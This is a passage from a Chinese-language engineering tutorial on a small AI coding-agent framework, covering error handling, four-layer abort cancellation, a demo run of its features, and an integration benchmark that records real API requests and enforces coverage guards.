        return f"'{field}': {e.message}"#'command': 123 is not of type 'string'
    except jsonschema.SchemaError:
        pass    # schema 自身写错了不该挡住工具执行

    # 3. 工具自定义校验，这个工具自己有没有特殊要求，比如Bash 工具——禁止危险命令
    error = tool.validate_input(input_data, context)
    if inspect.isawaitable(error):
        error = await error
    return error
```


> 校验放在 PreToolUse hook **之前**：参数都不合法，没必要惊动 hook 和权限系统。



#### 完整防御链

```
用户输入
   ↓
┌──────────────── 每轮循环顶部 ────────────────┐
│  ① abort_signal.is_set()  → [Aborted] 退出   │  ← Ctrl+C
│  ② turn > max_turns       → 停止             │  ← 死循环
└──────────────────────────────────────────────┘
   ↓
压缩（micro → auto）
   └─ ⑥ 摘要失败 → passthrough 保持原上下文；连续 3 次 → 熔断
   ↓
_call_llm()
   ├─ 网络/429/5xx  → with_retry 退避重试（最多 10 次，服从 retry-after）
   ├─ 400/401/404   → 立刻抛出，不浪费退避
   └─ 重试耗尽      → ③ 调用处 except → [API call failed] 优雅退出（可 /resume）
   ↓
解析响应
   └─ ④ 空响应 → 注入 nudge 重试，连续 3 次 → 报错退出
   ↓
_execute_tool()
   ├─ 未知工具名        → is_error 回填
   ├─ ⑤ 参数校验失败    → InputValidationError 回填（带可用参数列表）
   ├─ hook / 权限拒绝   → is_error 回填
   ├─ 工具内部抛异常    → is_error 回填
   └─ ⑦ 逃逸到 gather   → return_exceptions=True，转 is_error，不连累兄弟工具
   ↓
回到循环顶部
```

**每一条路径的终点都不是 traceback**——要么回填给模型让它自己修，要么优雅退出让用户能 resume。

---

#### 第 6 步：request_abort —— 中断必须立即生效，不能等下一轮

正确的中断是四层：

```
Ctrl+C
  ↓
① 告诉 Agent：取消
  ↓
② 停止产生新的 turn
  ↓
③ 取消正在等待的 LLM 请求
  ↓
④ 终止正在执行的工具 / subprocess
```

**① 记住当前活跃的 task，abort 时 cancel 它们**：[agent/loop.py:174-185](agent/loop.py#L174-L185)

```python
def request_abort(self):
    self._abort_signal.set()
    for task in list(self._active_tasks):
        if not task.done():
            task.cancel()                     # 立刻打断正在 await 的东西
```

**② LLM 请求包成 task**（第三层）：[agent/loop.py:333-346](agent/loop.py#L333-L346)

```python
llm_task = asyncio.create_task(self._call_llm(...))
self._active_tasks.add(llm_task)
try:
    response = await llm_task
except asyncio.CancelledError:
    yield "\n[Aborted]\n"        # 请求被打断，立即退出，不等下一轮
    return
finally:
    self._active_tasks.discard(llm_task)
```

这里有个容易踩的坑：`CancelledError` 继承的是 `BaseException`，不是 `Exception`。所以 [agent/retry.py](agent/retry.py) `with_retry` 里那句 `except Exception` **不会把它吞掉**——取消会一路穿透重试逻辑，冒到上面这个 `except asyncio.CancelledError`。这正是想要的。反过来，如果它是 `Exception` 的子类，重试代码会误以为这是可重试的 API 错误，把取消信号当网络抖动睡一觉再重试。

**③ 工具执行包成 task，执行前先查 abort**（第四层）：[agent/loop.py:752-756](agent/loop.py#L752-L756)（执行前查）+ [agent/loop.py:806-817](agent/loop.py#L806-L817)（执行中包 task）

```python
if context.abort_signal and context.abort_signal.is_set():
    return (tool, ToolResult(content="Tool cancelled: user interrupted", is_error=True))
...
tool_task = asyncio.create_task(tool.call(input_data, context))
self._active_tasks.add(tool_task)
try:
    result = await tool_task
except asyncio.CancelledError:
    result = ToolResult(content="Tool cancelled: user interrupted", is_error=True)
finally:
    self._active_tasks.discard(tool_task)
```

**④ 工具自己负责清理**：[tools/bash_tool.py:99-105](tools/bash_tool.py#L99-L105) —— BashTool 捕获取消，kill 子进程再 re-raise：

```python
except asyncio.CancelledError:
    if proc is not None and proc.returncode is None:
        proc.kill()      # Windows 上 kill == terminate，都是 TerminateProcess
    raise               # re-raise 让取消继续向上传播
```

这一层最关键：`cancel` 只会打断 await，**不会自动 kill 子进程**。如果 BashTool 不 catch 并 kill，`proc.communicate()` 被取消后，那个 `sleep 100` 的进程会变成孤儿继续在后台跑。工具必须自己打扫自己的战场。

**「执行前查 abort」和「包 task 取消」为什么两个都要**：查 abort 兜住「cancel 之后才轮到执行」的工具（cancel 时它还没进入 await）；包 task 兜住「正在 await 中被打断」的工具。只做一个，另一侧就会漏。

---

#### 兜底代码的三个陷阱

写兜底比写主逻辑更容易出错，因为**兜底路径平时不执行，错了也没人知道**。这三个坑都是在本项目的真实代码里踩到的，每个都藏了很久。

**陷阱一：兜底代码从来没被执行过**

[compact/compact.py](compact/compact.py) 里有一段完整的 PTL（prompt too long）重试逻辑：超长就丢掉最旧一组重试，最多 3 次。写得很认真。

但它**一次都没跑过**。因为判断"是否超长"靠的是 `summary.startswith("PROMPT_TOO_LONG")`，而生成摘要的函数在任何异常下都返回 `f"Summary failed: {e}"` —— 永远不可能以那个前缀开头。一个 if 条件不成立，让下面 20 行防御代码变成了纯装饰。

> **怎么防**：给兜底路径写测试。[test_resilience.py](test/test_resilience.py) 的每一条都在强制触发本来不该发生的情况。没有测试覆盖的 except 分支，要默认假设它是坏的。

**陷阱二：错误处理自己制造了新错误**

同一处，`"Summary failed: ..."` 被当成合法摘要，把整段历史替换掉了——**处理失败的代码，比失败本身破坏性更大**。

同类的坑还有一个：空响应重试时如果把空的 assistant 消息也追加进上下文，下一次 API 调用会直接 400（content 不能为空）。所以 [agent/loop.py:342](agent/loop.py#L342) 特意注释了"不把空 assistant 消息写进上下文"。

> **怎么防**：破坏性操作的失败分支，默认动作应该是**什么都不做**（passthrough），而不是"写入一个降级结果"。降级结果要显式设计过才能写。

**陷阱三：抄来的兜底，和你的并发模型不匹配**

给 mailbox 加文件锁时，直接移植了 OpenHarness 的 `exclusive_file_lock`（fcntl / msvcrt，跨平台，看起来很完备）。结果 12 线程并发发送丢了 29/180 条消息，并抛出：

```
OSError: [Errno 36] Resource deadlock avoided
```

原因：**Windows 的 `msvcrt.locking` 是按进程判定的，不是按文件句柄**。同进程第二个线程锁同一区间，会立刻报"避免死锁"而不是排队等待。

而 OpenHarness 的队友跑在**子进程**里（它有 subprocess / tmux / in_process 三种后端），只靠文件锁就够；mini-agent 的子 agent 是**同进程协程**，正好落在这把锁不覆盖的那一半。

修法是两层锁（[utils/file_lock.py:56-69](utils/file_lock.py#L56-L69)）：

```python
with _get_process_lock(str(path.absolute())):   # 第 1 层：进程内 threading.RLock
    with _exclusive_windows_lock(path):          # 第 2 层：跨进程 msvcrt/fcntl
        yield
```

> **怎么防**：抄兜底代码时，先问"**它防的那个场景，和我的场景是同一个吗**"。同样叫"文件锁"，防跨进程竞争和防线程竞争是两件事。这和上面 token 估算常数的教训是同一个道理。

---

#### 和参考原型 cc-haha 的差距

补上五道闸之后，还剩下这些原型有、mini-agent 没有的兜底。按值得补的优先级排：

| 兜底 | 原型做法 | mini-agent 现状 |
|---|---|---|
| **子 Agent 超时** | 无限阻塞是真实故障源 | ❌ [tools/agent_tool.py](tools/agent_tool.py) 没有 `asyncio.wait_for` |
| **子 Agent 崩溃返回部分结果** | 有 partial assistant 消息就返回，让父 agent 看到进展 | ❌ 一律返回 `Sub-agent failed`，前面的活全丢 |
| **空 tool_result 注入占位标记** | 空输出注入 `(Tool completed with no output)`，防止模型触发 `\n\nHuman:` 终止序列 | ❌ 空就是空 |
| **529 过载 → 切备用模型** | 连续 3 次 529 抛 `FallbackTriggeredError`，换模型继续 | ❌ 只有重试，没有降级模型 |
| **max_tokens 动态下调** | 解析"input + max_tokens 超限"错误，自动降 max_tokens 重试 | ❌ `max_tokens=8000` 硬编码 |
| **transcript 进循环前先写** | 否则"发完立刻杀进程"会导致 resume 找不到会话 | ⚠️ 每轮 assistant 后写，第一轮崩溃无救 |
| **并发工具失败隔离** | 只有 Bash 失败才级联取消兄弟工具，Read/WebFetch 失败不连坐 | ✅ 已补 `return_exceptions=True` + 异常转 is_error（粒度仍是"都不连坐"） |
| **中断即时生效（四层取消）** | Ctrl+C → 取消 LLM 请求 / 工具 / subprocess | ✅ 已补 `asyncio.Task.cancel` 四层，见第 6 步 |
| **Redis 断线自动重连** | — | ⚠️ 连接失败后整个进程不再重试 |
| **花费上限 / token 收益递减检测** | `maxBudgetUsd` + 连续 3 轮增量 < 500 判定原地打转 | ❌ 只有轮次上限 |
| **压缩失败熔断 / 超时 / passthrough** | `MAX_CONSECUTIVE_AUTOCOMPACT_FAILURES=3` + 25s 超时 + 空摘要回退 | ✅ 已补，见上文「压缩失败时…」 |

反过来也有原型没做、而我们必须自己做的：**Windows GBK 编码兜底**。原型 `utils/Shell.ts` 一律按 utf8 解码子进程输出，全仓库找不到 GBK/cp936 处理——中文 Windows 下子进程输出 GBK 字节流会直接乱码。这条只能自己补，抄不到。

---

#### 怎么验证这些闸真的在工作

[test_resilience.py](test/test_resilience.py) 十五组测试，全部用假 LLM 客户端，不联网不烧 token：

```bash
python test/test_resilience.py
```

```
1. API 重试退避      —— 错误分类 / 指数退避上界 / retry-after / 529 重试后成功 / 400 立刻抛
2. API 失败被兜住    —— 不可重试错误 → 优雅退出，不抛异常
3. max_turns         —— 5 轮上限下恰好调用 5 次 API 就停
4. 空响应            —— 重试 3 次后报错；只有 thinking 块也算空；有文本不误报
5. 参数校验          —— 漏参 → InputValidationError；自定义 validate_input 被调用
6. 中断              —— request_abort() 后下一轮不再调 API；下次 run 自动 clear（四层即时取消见第 6 步）
7.  压缩失败         —— 消息原样保留；连续 3 次熔断；成功后计数清零
8.  PTL 重试         —— 重试链真的执行，且每轮真实消息数递减（不是空转）
9.  并发失败隔离     —— 1 个工具逃逸异常，3 个 tool_use 全部拿到 tool_result
10. mailbox 并发     —— 12 线程发 × 3 线程 drain，180/180 条无丢失
11. token 估算       —— 中文 ≈ 666/千字符，英文 ≈ 250/千字符
12. 参数完整校验     —— 类型/范围/必填三类非法参数全部拦下，合法参数不误伤
13. 子 Agent 后台    —— spawn 立刻返回；3 个子 Agent 并行耗时 ≈ 1 个而非 3 个
14. 记忆生命周期     —— 签名去重、召回打点、stale 判定、删除清统计
15. dream 回滚       —— 子 agent 崩溃后记忆逐字节还原到 dream 前
```

三个关键测试手法：

- **断言 API 调用次数**。`max_turns=5` 就该恰好调 5 次，空响应就该恰好调 3 次——这类"闸门"类的机制，只测最终输出容易漏掉"多跑了几轮才停"的 bug。
- **断言"什么都没发生"**。第 7 组的核心断言是 `result.messages == original` —— 失败路径的正确行为是不改动任何东西，这比断言错误消息的文本更本质。
- **断言进度而非结果**。第 8 组数的是每轮"真实消息数"是否递减。如果只断言"最后成功了"，就发现不了那个「丢掉标记又插回标记、真实内容一条没少」的空转 bug。


---

### 17. 综合演示 — 一次跑通 8 个能力

前 16 章是拆开讲每个模块。这一章反过来：**一次运行把它们串起来**。下面所有输出都是真实运行结果，不是示意。

```bash
python test/clear_storage.py     # 先清空 Redis / Milvus
python test/demo_showcase.py     # 再跑演示
```

[demo_showcase.py](test/demo_showcase.py) 跑在一个独立的演示项目里（不污染 mini-agent 自身目录），项目内容很简单：

```
demo-project-a/
├── README.md              # 项目说明
├── settings.json          # 权限配置（mode: acceptEdits）
└── src/main.py            # PORT = 3000  /  API_KEY = "sk-test-broken"
```

> `settings.json` 里 `mode` 必须是 `acceptEdits` 或 `bypassPermissions`。默认的 `default` 模式在写操作前要走 CLI 交互确认，而演示是非交互跑的，stdin 读到空字符串会**一律拒绝**——所有写操作都会失败。

---

#### 阶段 1：参数校验 —— 非法参数在执行前被拦下

```
  timeout 传字符串     → 'timeout': '30s' is not of type 'integer'
  offset 传负数       → 'offset': -5 is less than the minimum of 0
  漏传必填字段           → missing required parameter(s): file_path. Read accepts: file_path, offset, limit
  合法参数             → 放行 (None)
```

> 三条错误消息都是**写给模型看**的：哪个字段、错在哪、期望什么。模型下一轮能自己改对。详见第 16 章。

---

#### 阶段 2：主循环 + 工具调用

给 Agent 一句自然语言：「读取 src/main.py，把 PORT 从 3000 改成 8080。只改这一处。」

```
  改动前 src/main.py: 'PORT = 3000\nAPI_KEY = "sk-test-broken"\n'
  改动后 src/main.py: 'PORT = 8080\nAPI_KEY = "sk-test-broken"\n'
  耗时 42.0s
  工具调用轨迹: Executing: Read → Executing: Edit
```

> 「先 Read 再 Edit」是模型自己决定的路径，没人告诉它要先读。`API_KEY` 那行原样保留——这是 prompt 里「不改没让你改的」在起作用（第 4 章）。

---

#### 阶段 3：后台子 Agent 并行

同时派 3 个子 Agent 干互相独立的活：

```
  spawn「统计 README」→ a_ew84iv3x
  spawn「统计 main.py」→ a_30hl1tea
  spawn「列出文件」→ a_kfw7cn63
  3 次 spawn 总耗时 110ms（立刻返回，不阻塞）
  等待 3 个子 Agent 并行完成...
    a_ew84iv3x  completed   2.2s   统计 README
    a_30hl1tea  completed   4.1s   统计 main.py
    a_kfw7cn63  completed   3.1s   列出文件
  并行墙钟 4.6s   串行需 11.8s   省了 7.2s
  完成通知 3 条，形式=user / str（普通文本，不是 tool_result）
      [Background Task a_ew84iv3x completed successfully, exit code 0, took 4.4s]
        Description: 统计 README
```

两个数字是重点：

- **spawn 只花 2ms** —— `Agent(...)` 立刻返回 task_id，不等子 Agent 跑完
- **墙钟 4.6s vs 串行 11.8s** —— 三个子 Agent 真的在同时跑

这来自 `run_in_background` 默认 true（[tools/agent_tool.py](tools/agent_tool.py)）。传 `run_in_background=false` 会退回逐个等待——**单个委托时反而更划算**，因为不用再多花一轮调 `TaskOutput` 取结果。

> 完成通知必须是**普通 user 消息**而不是 `tool_result`：创建任务那次调用已经收到过 "launched in background" 的结果了，同一个 `tool_use_id` 挂两条 `tool_result` 会让下一次 API 调用 400。

---

#### 阶段 4：记忆写入 → 去重 → 召回打点

```
  演示前已有记忆 0 条
  写入 demo-port-config → 现有 1 条
  同内容换名再写 → 记忆数仍为 1 条，返回已有文件 demo-port-config.md（签名去重生效）
  写入不同内容 → 2 条
    usage: demo-port-config       用过 2 次
    usage: demo-stack             用过 1 次
  stale 候选（60 天没召回）: 无（都是刚用过的）
```

第二条记忆的正文和第一条只差几个空格（`PORT   已从` vs `PORT 已从`），名字也换了——签名归一化后仍识别为重复，跳过写入并返回已有文件路径（第 6 章）。

---

#### 阶段 5：Session 持久化

```
  session_id = 7d29a1e1e853
  转录文件 7d29a1e1e853.jsonl  1160 B
  Redis 读回 6 条消息, meta.goal=''
  会话元数据 sessions/index.json 存在=True, 329 B
```

> 文件和 Redis 双写。Redis 连不上时静默降级到纯文件，运行不受影响（第 8 章）。

---

#### 阶段 6：Worktree 隔离

```
  Created worktree at ...\demo-project-a\.claude/worktrees\demo-sprint on branch worktree/demo-sprint.
  隔离区内改写 src/main.py → 'PORT = 9999\nAPI_KEY = "sk-fixed-in-worktree"\n'
  主目录 src/main.py 仍为 → 'PORT = 8080\nAPI_KEY = "sk-test-broken"\n'
  Exited worktree. Your work is preserved at ...\.claude/worktrees\demo-sprint
```

同一个 `src/main.py`，隔离区里是 9999，主目录仍是阶段 2 改出来的 8080——两份互不影响（第 13 章）。

> ⚠️ [utils/worktree.py:144](utils/worktree.py#L144) 用的是 `os.getcwd()` 而不是 `context.working_dir`。所以演示脚本必须先 `os.chdir(DEMO_DIR)`，否则隔离区会建到 mini-agent 自己的目录里。这与"运行时数据跟随项目目录"的设计不一致，是个待修的点。

---

#### 阶段 7：压缩失败兜底

```
[Compact #1: compressing context (7 rounds, 12 messages)...]
[Compact failed (1/3): context unchanged]
  摘要失败 → 消息数 12（压缩前 12），内容一致=True
  连续失败计数 = 1/3
[Compact #2 ...]  [Compact failed (2/3): context unchanged]
[Compact #3 ...]  [Compact failed (3/3): context unchanged]
[Compact disabled after repeated failures]
  再失败两次 → 计数 3，后续 check_and_compact 直接跳过（熔断）
  token 估算：1000 中文字 ≈ 666 token，1000 英文字符 ≈ 250 token
```

`内容一致=True` 是这段的全部意义：**压缩失败时消息列表逐条不变**。修复前这里会把 `"Summary failed: ..."` 当成摘要写进去，一次网络抖动就销毁整段历史（第 7 章）。

---

#### 阶段 8：mailbox 并发安全

```
  8 个发送线程 × 10 条 + 3 个 drain 线程
  收到 80/80 条唯一消息 —— 无丢失
```

`drain` 的「读 + 清空」整体持锁，且锁是进程内 + 跨进程双层的（第 11 章）。

---

#### 跑完之后盘上留下什么

```
memory\demo-port-config.md      138 B   ← 记忆文件
memory\demo-stack.md            150 B
memory\MEMORY.md                129 B   ← 记忆索引
memory\usage_index.json         179 B   ← 召回统计
7d29a1e1e853.jsonl             1160 B   ← 会话转录
sessions\index.json             329 B   ← 会话元数据
.claude\tmp\tasks\a_*.out    73~204 B   ← 3 个后台子 Agent 的输出
.claude\mailbox\*.jsonl                 ← 各 Agent 的 inbox
.claude\mailbox\*.jsonl.lock      1 B   ← inbox 锁文件
.claude\worktrees\demo-sprint\          ← 隔离区（ExitWorktree 选了 keep）
src\main.py                      41 B   ← 被 Agent 改过：PORT = 8080
```

> 所有运行时数据都落在项目目录里，不写系统临时目录——删掉整个项目目录就等于彻底清干净。


---

### 18. 集成 Benchmark — 单元测试全绿，为什么还是跑不通 ⭐⭐⭐⭐⭐

**第 18 步：`RecordingClient` 替换 LLM 客户端 → 录下每次 API 请求真正收到的 system/messages/tools → 断言「第 N 轮产生的状态在第 N+1 轮可见」→ `FLOW_NODES` 覆盖守卫防止新功能漏接**

所属文件：`test/benchmark_integration.py` — `RecordingClient` / `FLOW_NODES` / `check(..., nodes=[...])`

#### 一句话定义

前面 17 章讲的是每个模块**自己**怎么工作。这一章讲的是**模块之间接没接上**——这是两件完全不同的事，而且后者的失败方式更隐蔽。

---

#### 问题：179 项单元测试全绿，功能就是不生效

真实发生过的事：条件 CLAUDE.md 规则（第 14 章）——写了 `paths: '**/*.py'` 的规则，本该在 Agent 碰了 `.py` 文件之后才注入。

单元测试全过：
- `_classify()` 能正确把有 paths 的规则分到 `_conditional_rules` ✓
- `activate_rules_for_paths()` 能正确匹配 glob 并激活 ✓
- `get_active_conditional_rules()` 能返回激活列表 ✓
- PromptBuilder 能把传入的规则拼进 system prompt ✓

**每一环都对，链条就是不通。** 因为断点在环与环之间，没有任何一个单元测试的视野覆盖到它。

这个 bug 实际上有**两层**，修了外层还留着内层：

| 层 | 断在哪 | 症状 |
|---|---|---|
| 外层 | system prompt 只在 `run()` 里 build 一次 | 就算规则激活了，也进不了后续轮次的 prompt |
| 内层 | `_parse_frontmatter` 是逐行 `key: value` 解析器，不认 YAML 块列表 | `paths` 根本没解析出来，规则从一开始就没被识别成条件规则 |

只修外层（改成每轮重建 system prompt）时，测试看起来"修好了"——因为用内联写法 `paths: **/*.py` 能过。直到集成 benchmark 用块列表写法跑，才暴露出内层：

```yaml
paths:
  - '**/*.py'      ← 这行没有冒号，被逐行解析器整行跳过
```

结果是 `paths` 值为空 → 规则被归类成**无条件规则每轮注入**，条件激活功能静默失效。

> 判断它是缺陷而不是设计的依据：`skills/loader.py` 处理同样的块列表语法一直是对的。**两个加载器对同一份语法行为不一致**，这种不对称几乎总是 bug 的信号。

---

#### 集成断裂的两种形态

```
形态 1：装配断裂 —— 建了、传了，但循环里从没调用
   build_everything() 里 new 出来 ✓
   AgentLoop(...) 参数里传进去 ✓
   self.xxx = xxx 存下来 ✓
   ...然后再也没人读过它 ✗

形态 2：跨轮传播断裂 —— 更新了状态，下一轮的消费方读不到
   第 N 轮：工具执行完 → 激活了某个状态 ✓
   第 N+1 轮：消费方读的是**上一轮就固化好的快照** ✗
```

形态 2 更阴险，因为两端的代码都是对的，错的是**时序**。

还有第三种，是把上面两组检查都写完之后才发现的：

```
形态 3：副作用落错地方 —— 调用成功、返回正常、就是改错了目标
   工具执行了 ✓
   返回 is_error=False ✓
   tool_result 正常回填 ✓
   ...改动落在了另一个目录 ✗
```

真实案例：`EnterWorktree` 之后，`Write("src/main.py")` **写进了主目录**，隔离区纹丝不动。

原因是切换只做了一半——`os.chdir()` 改了进程 cwd，但文件工具解析相对路径用的是 `context.working_dir`，那个没改。于是 Bash 在隔离区、Read/Write 在主目录，两套路径基准分叉了。

这个 bug 骗过了前面所有检查：装配是全的（A 组过）、状态传播没问题（B 组过）、消息序列合法（C 组过）、工具返回成功（F 组过）。**没有任何一条断言过"东西写到哪儿去了"。**

---

#### 核心手法：录下真正发出去的请求

单元测试断言的是"函数返回了什么"，集成测试要断言的是"**API 真正收到了什么**"。所以把 LLM 客户端换成录制器：

[test/benchmark_integration.py](test/benchmark_integration.py)：

```python
class RecordingClient:
    """替换 loop.client —— 录下每一次 API 请求的完整内容"""
    async def create(self, **kw):
        # 深拷贝 messages —— 后续轮次会就地修改同一个 list
        self.calls.append({
            "system":   kw.get("system", ""),
            "messages": json.loads(json.dumps(kw.get("messages", []), default=str)),
            "tools":    kw.get("tools", []),
        })
        return types.SimpleNamespace(content=self._script(len(self.calls)))
```

两个关键点：

- **必须深拷贝 messages**。`context.messages` 是同一个 list 被逐轮就地修改的，直接存引用的话，跑完之后所有轮次看到的都是最终状态，跨轮断言全部失效——这个测试本身就成了摆设。
- **装配用真实的 `build_everything()`**，只换客户端。手搭假环境就测不出装配问题了，那恰恰是要测的东西。

于是断言可以这么写：

```python
loop, rec, _ = build_loop(work, script)
asyncio.run(drain(loop, "看一下 src/main.py"))

assert MARK not in rec.system_at(1), "第 1 轮就出现了规则 —— 说明没走条件激活"
assert MARK in rec.system_at(2), "触碰 .py 后规则没进第 2 轮的 system prompt"
```

**两条断言缺一不可**：只断言第 2 轮有，那么"每轮都无条件注入"这个 bug 会照样通过。

---

#### 八组检查

```bash
python test/benchmark_integration.py     # 35 条
```

| 组 | 条数 | 查什么 | 抓的是哪类问题 |
|---|---|---|---|
| **A 装配** | 4 | 10 个组件非 None、循环里有调用点、33 个 schema 合法、真进了请求 | 形态 1 |
| **B 跨轮** | 5 | 条件规则 / 条件技能 / 记忆索引 / 任务通知 / mailbox | 形态 2 |
| **C 序列** | 4 | tool_use 配对、无空 content、role 交替、thinking 已过滤 | API 400 |
| **D 持久化** | 3 | transcript、index.json、去重、usage 真落盘 | 写了没生效 |
| **E 上下文** | 2 | 大结果落盘、MicroCompact 作用在真实请求上 | 算了没用上 |
| **F 其余节点** | 11 | 两个闸门、四道关卡、分区、compact、resume、dream、双写 | 各节点未接入 |
| **H 副作用落点** | 3 | worktree 隔离、Write/Edit 落盘、Team 配置位置 | **形态 3**（见下） |
| **I 上下文不变量** | 1 | 工具执行期间 cwd 与 `context.working_dir` 不许分叉 | 形态 3 |
| **G 守卫** | 2 | 节点全覆盖、工具全覆盖 | 忘了接 |

A2 那条值得单独说——它是**静态检查**：

```python
for attr in ("prompt_builder", "claude_md_loader", ..., "micro_compact"):
    # 找 self.xxx 的「读取」用法：排除掉 self.xxx = ... 这种赋值行
    uses = [l for l in src.splitlines()
            if f"self.{attr}" in l and not re.match(rf"\s*self\.{attr}\s*=", l)]
    if not uses:
        dead.append(attr)
assert not dead, f"注入了但循环里从未使用: {dead}"
```

扫 `agent/loop.py` 的源码，找"只有赋值语句、没有任何读取"的组件。形态 1 的断裂用这一条就能兜住，成本极低。

---

#### 覆盖守卫：让「忘了接」自己变成红灯

前面这些检查解决的是**已知**节点。但真正的痛点是：**每加一个新功能，就多一个可能忘接的地方**。

做法是把第 1 章那张流程图落成一张节点清单：

```python
FLOW_NODES = {
    # ---- Loop 前：装配 ----
    "pre.config":        "加载 .env → Config",
    "pre.registry":      "ToolRegistry 注册全部工具",
    ...
    # ---- Loop 中：每轮 ----
    "loop.gate_abort":   "⓪ abort 闸门",
    "loop.cond_rule":    "⑬ 条件 CLAUDE.md 规则激活",
    ...
    # ---- Loop 后 ----
    "post.extract":      "MemoryExtractor 提取 + 去重",
}    # 当前共 37 个节点
```

每条检查声明自己覆盖哪些节点：

```python
check("B1 条件 CLAUDE.md 规则跨轮注入", b1,
      ["pre.claude_md", "loop.cond_rule", "loop.rebuild_sp"])
```

最后一道守卫断言全覆盖：

```python
missing = sorted(set(FLOW_NODES) - COVERED)
if missing:
    raise AssertionError(
        f"{len(missing)} 个流程节点没有任何集成检查覆盖：\n{lines}\n"
        "—— 新加的功能必须补一条 check(..., nodes=[...])")
```

往清单里加一个没写检查的节点，立刻红灯：

```
[FAIL]  G1 流程节点全覆盖
        1 个流程节点没有任何集成检查覆盖：
          loop.new_feature     ⑭ 我刚加的新功能（故意不写检查）
          —— 新加的功能必须补一条 check(..., nodes=[...])
```

**加功能的流程因此变成：改代码 → 往 `FLOW_NODES` 加一行 → benchmark 逼你补检查。** 「忘了接入」这件事本身成了会失败的测试。

> 这条守卫不检查功能对不对，只检查**有没有人在看**。它的全部价值就是把一个靠自觉的事情变成机械强制的事情。

---

#### 守卫也会漏 —— 它只保证一个方向

上面那个 worktree 的 bug 发生时，G1 是**绿的**，报告"37 个节点全部有检查覆盖"。它没撒谎，但也没帮上忙。

原因是这条守卫只保证了一个方向：

```
它保证的：   声明了的节点 → 必须有检查      ✓
它保证不了： 该声明的东西 → 必须被声明      ✗
```

`FLOW_NODES` 是照着第 1 章那张流程图手工建的，而那张图画的是**主循环**。worktree、MCP、多 Agent、Team 这些不是循环里的步骤，是**模型调用的工具**，在图上只占 ⑪ 里的一个 `tool.call()`。整类子系统就这么被"合法地"漏掉了——照着一张图建清单，就继承了那张图的视野边界。

**手工维护的清单，只能抓住你记得写下来的东西。**

---

#### 闭环：让清单从代码派生

修法是加第二条守卫，枚举的对象换成 `ToolRegistry`——它是代码里客观存在的，不靠人记：

```python
all_tools = set(registry.get_names())              # 33 个，从注册表读
uncovered = all_tools - TOOLS_COVERED - WAIVED     # 减去真调用过的、显式豁免的
assert not uncovered, f"{len(uncovered)} 个工具既没有集成检查也没写豁免"
```

两个关键设计：

**① `TOOLS_COVERED` 是自动采集的，不靠声明。** 在 `build_loop` 里包一层 `_execute_tool`，工具真正被执行时才记一笔：

```python
async def tracking_execute(tool_use, ctx):
    TOOLS_COVERED.add(tool_use.name)
    return await orig_execute(tool_use, ctx)
```

这样"写了检查但其实没调到"的假覆盖也会被戳穿。

**② 豁免必须写理由，而且会过期。** 18 个工具因为依赖外网、需要交互 stdin、需要活的 MCP 网关等原因豁免：

```python
TOOL_COVERAGE_WAIVED = {
    "WebSearch":       "依赖外网",
    "AskUserQuestion": "需要交互式 stdin",
    "mcp":             "需要活的 MCP 网关",
    ...
}
```

守卫同时反向检查——豁免表里出现已经不存在的工具就报错：

```python
stale = sorted(WAIVED - all_tools)
assert not stale, f"豁免表里有已不存在的工具（该清理了）: {stale}"
```

> 这条当场就抓到了东西：我按 `ListMcpResources` 写了豁免，而注册表里的真名是 `mcp__ListMcpResources`。名字对不上 = 豁免其实没生效 = 那个工具处于"以为豁免了、实际裸奔"的状态。

**两条守卫的分工**：G1 管流程节点（手工清单，覆盖循环步骤），G2 管工具（代码派生，覆盖工具子系统）。加工具这个动作本身就会触发 G2，比"记得加节点"硬得多。

---

#### 断言层次：调用成功 ≠ 改对了

工具类的检查还有个陷阱——断言写在"调用发生了"这一层，就抓不住形态 3。对比：

```python
# ✗ 浅断言：worktree 的 bug 能大摇大摆通过
assert not result.is_error

# ✓ 深断言：断言副作用落在哪
assert read(worktree / "src/main.py") == "WT_VERSION"   # 隔离区变了
assert read(main / "src/main.py")     == "MAIN_VERSION"  # 主目录没变
```

**两条缺一不可**。只断言隔离区变了，"两个目录都被改"这种情况照样通过。

所以 H 组的规则是：**凡是有状态副作用的工具（Write/Edit/EnterWorktree/TeamCreate/TaskCreate），检查必须断言东西落在哪，不能只断言返回成功。**

I 组则把这件事上升成通用不变量——每次工具执行后，`os.getcwd()` 和 `context.working_dir` 必须指向同一个地方：

```python
bad = [(n, c, w) for n, c, w in seen if not _same_path(c, w)]
assert not bad, "工具执行后 cwd 与 context.working_dir 分叉 —— Bash 和文件工具会操作不同目录"
```

有了这条，将来任何一个新的"目录切换"功能只改一半，都会当场红灯，不用等到有人手写针对性检查。

---

#### 三层测试的分工

| 层 | 脚本 | 数量 | 回答什么问题 |
|---|---|---|---|
| 单元 | `benchmark_framework` + `_extended` | 179 | 每个模块自己算得对吗 |
| 容错 | `test_resilience` | 15 | 出错时兜得住吗（第 16 章） |
| 集成 | `benchmark_integration` | 35 | 模块之间接上了吗 |
| 端到端 | `verify_all` | 15 个模块 | 在真实项目里跑得起来吗 |

前三层都不联网、不烧 token（集成层会把 Redis/Milvus 指到不可达地址，走降级分支），改完代码全跑一遍十几秒。

```bash
python test/benchmark_framework.py           # 80
python test/benchmark_framework_extended.py  # 99
python test/test_resilience.py               # 15
python test/benchmark_integration.py         # 35  ← 本章
```

> **为什么集成测试值得单独一层？** 因为单元测试的覆盖率再高，也覆盖不到"两个正确的模块之间那条没人负责的缝"。这一章开头那个条件规则的 bug，四个单元测试全绿——缝隙不在任何一个函数里。

---

#### 附带收获：它还会抓住"修 A 引入 B"

修条件规则 bug 的办法是**每轮重建 system prompt**。改完之后单元测试全绿，集成检查也全绿——但整个 benchmark 开始**随机超时**，每次卡在不同的检查上。

用 `faulthandler.dump_traceback_later()` 打栈，看到的是：

```
prompt/builder.py:443  build()
  → session/resume.py:130    get_latest()
  → session/transcript.py:182 list_sessions()
  → session/redis_store.py:147 → redis GET（阻塞 socket 读）
```

`build()` 里有一段拼"上次会话摘要"的逻辑，它要打远程存储。原来 `build()` 每次对话只调一次，这个开销无所谓；改成**每轮调**之后，就变成每次 LLM 调用前都做一次跨网络往返。而且是三次——`list_sessions()` 一次，`get_latest()` 里的 `resume()` 一次，`build_summary()` 里再 `resume()` 一次。

修法是缓存：上次会话的摘要在一次对话里不会变，算一次就够。

> 这类问题单元测试永远抓不到——`build()` 的单测传的是假的 `session_resume`，返回速度是内存级的。**只有在真实装配下反复跑，性能回归才会显形。**
>
